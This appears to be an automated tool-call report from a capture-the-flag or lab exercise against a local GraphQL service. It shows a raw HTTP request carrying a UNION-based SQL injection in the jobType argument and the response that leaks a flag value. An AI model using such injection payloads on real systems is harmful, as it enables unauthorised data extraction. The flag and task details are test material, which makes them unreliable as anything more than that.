# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: sqli_packet_extract_descriptio
- **Call ID**: 3Iib2eAvG23hS6zzPddTz7oDREW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /graphql/ HTTP/1.1
    Host: 127.0.0.1:32809
    Content-Type: application/json

    {"query":"{ jobs(jobType: \"normal' UNION SELECT id,2,description,4 FROM jobs-- \") { id type } }"}
redirect-times: 0
show-request: "yes"
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32809/graphql/ (https=false)
[info] request packet (201 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
Content-Type: application/json
Content-Length: 99

{"query":"{ jobs(jobType: \"normal' UNION SELECT id,2,description,4 FROM jobs-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 128ns, connect: 324.417µs, server: 8.667744ms, total: 9.333101ms
[info] response: HTTP/1.1 200 OK (body size: 174)
[info] request packet [size:201] saved to /home/djx/yakit-projects/temp/http-request-255384853.txt
[info] response packet [size:300] saved to /home/djx/yakit-projects/temp/http-response-872741150.txt
[info] response packet (300 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:08:49 GMT
server: uvicorn
content-type: application/json
Content-Length: 174

{"data": {"jobs": [{"id": 1, "type": "reactjs"}, {"id": 2, "type": "django"}, {"id": 3, "type": "flag{3c8f1e0c-ed42-4e5f-a038-61d9c40b9fc9}"}, {"id": 4, "type": "angular"}]}}
``````````

## STDERR

(empty)
